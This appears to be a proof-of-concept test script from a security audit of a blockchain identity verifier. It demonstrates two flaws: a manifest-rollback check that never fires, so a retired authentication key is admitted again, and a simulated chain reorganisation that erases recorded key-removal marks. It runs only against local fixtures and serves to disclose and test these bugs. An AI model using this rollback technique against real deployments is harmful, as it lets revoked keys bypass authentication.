#!/usr/bin/env python3
"""
PoC 03: Dead SL-IDEN-008 MANIFEST_ROLLBACK Enforcement Across All 14 Domain
Entrypoints + Reorg Wipes Permanent `removed_sets` Marks.

Confirms two concrete vulnerabilities in tools/seallink_verifier.py:
  3A (HIGH): resolve_manifest() defaults to record_head=False (line 2879), and
     EVERY SINGLE domain entrypoint (verify_auth_challenge, admit_and_reserve,
     verify_session_open, verify_bearer_session, verify_owner_command,
     verify_statement, verify_set_entry [default], verify_migration,
     verify_federation_disclosure, etc.) invokes resolve_manifest without
     record_head=True! Consequently, journal.manifest_heads is NEVER populated
     during protocol execution, rendering SL-IDEN-008 MANIFEST_ROLLBACK dead
     code and allowing a stale/reorged older manifest (seq=1, containing a
     previously removed sets.auth key) to be replayed and ADMITTED after seq=2!
  3B (HIGH): Even when resolve_manifest(..., record_head=True) IS explicitly
     called, on a chain reorg where the previously recorded anchoring tx is no
     longer on the active chain (prev_active == False), lines 2928-2936 skip
     the removed_sets check AND reset new_removed = {}, permanently erasing
     previously recorded set-removal marks in direct violation of SPEC-03 §3.2
     ("retaining all recorded removal marks and seal closures").
"""

from __future__ import annotations

import copy
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import build_refusal_matrix as rm
import seallink_ref as sl
import seallink_verifier as sv


def _h32(label: str) -> str:
    return sl.sha256(f"poc03:{label}".encode("utf-8")).hex()


def _kp(label: str) -> dict:
    sk = sl.deterministic_privkey(f"poc03:{label}")
    return {"sk": sk, "xonly": sl.xonly_pubkey(sk), "comp": sl.compressed_pubkey(sk)}


def _spk_hex(pol: dict) -> str:
    return sl.compile_script_policy(pol)[0].hex()


def test_3a_manifest_rollback_dead_across_domain_entrypoints() -> None:
    fx = rm._base_invocation_fixture()
    chain = fx["chain"]
    v = sv.Tier1Verifier()
    j = sv.FencedJournal(_h32("j-3a"))

    alice_own_pol = fx["_alice_owner_pol"]
    alice_reg = fx["_alice_reg"]
    alice_gr = fx["_keys"]["alice_gr"]

    k1 = _kp("alice-auth-k1")
    k2 = _kp("alice-auth-k2")
    s1_pol = {"kind": "key", "pk": _kp("s1")["comp"]}
    s2_pol = {"kind": "key", "pk": _kp("s2")["comp"]}
    s1_tx = _h32("s1-tx")
    s2_tx = _h32("s2-tx")
    chain["txs"][s1_tx] = {"confirmed_height": 748900, "outputs": {"0": {"script_pubkey_hex": _spk_hex(s1_pol)}}}
    chain["txs"][s2_tx] = {"confirmed_height": 748900, "outputs": {"0": {"script_pubkey_hex": _spk_hex(s2_pol)}}}

    # Manifest seq=1 has k1; Manifest seq=2 rotates to k2 (removing k1!).
    ah1, aps1 = rm.make_salted_auth_set(
        "id/alice", [{"key": k1["xonly"], "label": "k1", "seal": {"script_policy": s1_pol, "txid": s1_tx, "vout": 0}}], seq=1, salt_prefix="p3a-1"
    )
    ah2, aps2 = rm.make_salted_auth_set(
        "id/alice", [{"key": k2["xonly"], "label": "k2", "seal": {"script_policy": s2_pol, "txid": s2_tx, "vout": 0}}], seq=2, salt_prefix="p3a-2"
    )
    man1 = {"network": "main", "owner": "id/alice", "seq": 1, "sets": {"auth": {"seq": 1, "sha256": sl.content_addr(ah1)}}, "type": "seallink-manifest/1"}
    man2 = {"network": "main", "owner": "id/alice", "seq": 2, "sets": {"auth": {"seq": 2, "sha256": sl.content_addr(ah2)}}, "type": "seallink-manifest/1"}
    m1h, m2h = sl.content_addr(man1), sl.content_addr(man2)
    chain["manifests"][m1h] = man1
    chain["manifests"][m2h] = man2

    # Step 1: Observe seq=2 via verify_auth_challenge (and admit_and_reserve)!
    chain_v2 = copy.deepcopy(chain)
    upd2_tx = _h32("alice-upd-seq2")
    chain_v2["names"]["id/alice"] = sv.make_name_history(
        "id/alice", alice_reg, alice_own_pol,
        {"link": {"grant": alice_gr["xonly"]}, "m": {"h": m2h, "s": 2}},
        first_height=748000, update_height=749500, update_txid=upd2_tx,
    )
    chain_v2["txs"][upd2_tx] = {"confirmed_height": 749500, "outputs": {}}

    n1 = _h32("auth-nonce-1")
    j.auth_nonces[n1] = {"expires_at": chain["now"] + 60, "issued_at": chain["now"], "service_id": "sso.example.org", "used": False}
    ch1_p = {
        "auth_alg": "bip340", "auth_pubkey": k2["xonly"], "expires_at": chain["now"] + 60,
        "genesis": rm.GENESIS_MAIN, "issued_at": chain["now"], "name": "id/alice",
        "network": "main", "nonce": n1, "service_id": "sso.example.org", "type": "seallink-auth-challenge/1",
    }
    res_v2 = v.verify_auth_challenge(
        sl.sign_envelope(ch1_p, [k2["sk"]]), sv.ChainView(chain_v2), j, "sso.example.org",
        presented_manifests={m2h: man2}, auth_proof=aps2[0],
    )
    assert res_v2.verdict == "ADMIT", f"seq=2 auth failed: {res_v2}"
    # BUG PROOF: journal.manifest_heads is STILL EMPTY after verify_auth_challenge!
    assert len(j.manifest_heads) == 0, f"Expected empty manifest_heads, got {j.manifest_heads}"

    # Step 2: Roll back chain view to older seq=1 (man1 with retired k1) on the SAME journal!
    # Because record_head=False was used, MANIFEST_ROLLBACK NEVER FIRES — retired k1 ADMITS!
    chain_v1 = copy.deepcopy(chain)
    upd1_tx = _h32("alice-upd-seq1")
    chain_v1["names"]["id/alice"] = sv.make_name_history(
        "id/alice", alice_reg, alice_own_pol,
        {"link": {"grant": alice_gr["xonly"]}, "m": {"h": m1h, "s": 1}},
        first_height=748000, update_height=749000, update_txid=upd1_tx,
    )
    chain_v1["txs"][upd1_tx] = {"confirmed_height": 749000, "outputs": {}}
    n2 = _h32("auth-nonce-2")
    j.auth_nonces[n2] = {"expires_at": chain["now"] + 60, "issued_at": chain["now"], "service_id": "sso.example.org", "used": False}
    ch2_p = {
        "auth_alg": "bip340", "auth_pubkey": k1["xonly"], "expires_at": chain["now"] + 60,
        "genesis": rm.GENESIS_MAIN, "issued_at": chain["now"], "name": "id/alice",
        "network": "main", "nonce": n2, "service_id": "sso.example.org", "type": "seallink-auth-challenge/1",
    }
    res_v1_rollback = v.verify_auth_challenge(
        sl.sign_envelope(ch2_p, [k1["sk"]]), sv.ChainView(chain_v1), j, "sso.example.org",
        presented_manifests={m1h: man1}, auth_proof=aps1[0],
    )
    assert res_v1_rollback.verdict == "ADMIT", f"Expected rollback exploit ADMIT, got {res_v1_rollback}"
    print("[CONFIRMED 3A HIGH] SL-IDEN-008 MANIFEST_ROLLBACK is dead across domain entrypoints:")
    print(f"  After seq=2 verify_auth_challenge: len(journal.manifest_heads) = {len(j.manifest_heads)}")
    print(f"  Subsequent rollback to seq=1 (retired k1): verdict = {res_v1_rollback.verdict} (expected REFUSE MANIFEST_ROLLBACK)")


def test_3b_reorg_wipes_permanent_removed_sets_marks() -> None:
    fx = rm._base_invocation_fixture()
    chain = fx["chain"]
    v = sv.Tier1Verifier()
    j = sv.FencedJournal(_h32("j-3b"))

    alice_own_pol = fx["_alice_owner_pol"]
    alice_reg = fx["_alice_reg"]
    k1 = _kp("3b-k1")
    s1_pol = {"kind": "key", "pk": _kp("3b-s1")["comp"]}
    s1_tx = _h32("3b-s1-tx")
    chain["txs"][s1_tx] = {"confirmed_height": 748900, "outputs": {"0": {"script_pubkey_hex": _spk_hex(s1_pol)}}}
    ah1, _ = rm.make_salted_auth_set(
        "id/alice", [{"key": k1["xonly"], "label": "k1", "seal": {"script_policy": s1_pol, "txid": s1_tx, "vout": 0}}], seq=1, salt_prefix="p3b-1"
    )
    ah2, _ = rm.make_salted_auth_set(
        "id/alice", [{"key": k1["xonly"], "label": "k1-resurrected", "seal": {"script_policy": s1_pol, "txid": s1_tx, "vout": 0}}], seq=1, salt_prefix="p3b-res"
    )

    # seq=1: sets.auth present (seq=1)
    man1 = {"network": "main", "owner": "id/alice", "seq": 1, "sets": {"auth": {"seq": 1, "sha256": sl.content_addr(ah1)}}, "type": "seallink-manifest/1"}
    # seq=2: sets.auth REMOVED (records removed_sets["auth"] = 1!)
    man2 = {"network": "main", "owner": "id/alice", "seq": 2, "type": "seallink-manifest/1"}
    # seq=3 (post-reorg): sets.auth RE-ADDED with seq=1 (<= removed mark 1 -> MUST refuse MANIFEST_ROLLBACK per SPEC-03 §3.2!)
    man3_resurrect = {"network": "main", "owner": "id/alice", "seq": 3, "sets": {"auth": {"seq": 1, "sha256": sl.content_addr(ah2)}}, "type": "seallink-manifest/1"}

    def _run_resolve(man_obj: dict, upd_txid: str, upd_h: int, drop_prev_txid: str | None = None) -> tuple:
        mh = sl.content_addr(man_obj)
        chain["manifests"][mh] = man_obj
        chain["names"]["id/alice"] = sv.make_name_history(
            "id/alice", alice_reg, alice_own_pol, {"m": {"h": mh, "s": man_obj["seq"]}},
            first_height=748000, update_height=upd_h, update_txid=upd_txid,
        )
        chain["txs"][upd_txid] = {"confirmed_height": upd_h, "outputs": {}}
        if drop_prev_txid is not None:
            chain["txs"].pop(drop_prev_txid, None)  # Simulates chain reorg where previous anchoring tx is no longer confirmed!
        cv = sv.ChainView(chain)
        nrec, nerr = v.resolve_name("id/alice", cv)
        assert nerr is None and nrec is not None
        return v.resolve_manifest("id/alice", nrec, {mh: man_obj}, cv, j, record_head=True)

    tx1, tx2, tx3 = _h32("3b-tx1"), _h32("3b-tx2"), _h32("3b-tx3")
    m1, e1 = _run_resolve(man1, tx1, 749100)
    assert e1 is None and m1 is not None
    m2, e2 = _run_resolve(man2, tx2, 749200)
    assert e2 is None and m2 is not None
    # Verify removed_sets["auth"] == 1 IS recorded in journal.manifest_heads:
    mh_key = ("id/alice", f"{alice_reg['txid']}:{alice_reg['vout']}")
    assert j.manifest_heads[mh_key]["removed_sets"] == {"auth": 1}

    # Now reorg drops tx2 from active chain (prev_active == False), and presents man3_resurrect with sets.auth.seq == 1!
    # SPEC-03 §3.2 line 137: on reorg, verifier MUST retain all recorded removal marks -> MUST refuse MANIFEST_ROLLBACK!
    m3, e3 = _run_resolve(man3_resurrect, tx3, 749250, drop_prev_txid=tx2)
    assert e3 is None and m3 is not None, f"Expected reorg wipe exploit ADMIT, got {e3}"
    assert j.manifest_heads[mh_key].get("removed_sets", {}) == {}, "removed_sets was wiped!"
    print("[CONFIRMED 3B HIGH] Chain reorg wipes permanent removed_sets marks in resolve_manifest (lines 2928-2936):")
    print("  Before reorg: removed_sets = {'auth': 1}")
    print(f"  After reorg with resurrected sets.auth (seq=1 <= 1): err = {e3}, new removed_sets = {j.manifest_heads[mh_key].get('removed_sets', {})}")


if __name__ == "__main__":
    test_3a_manifest_rollback_dead_across_domain_entrypoints()
    test_3b_reorg_wipes_permanent_removed_sets_marks()
    print("\nALL PoC 03 EXPLOITS CONFIRMED.")
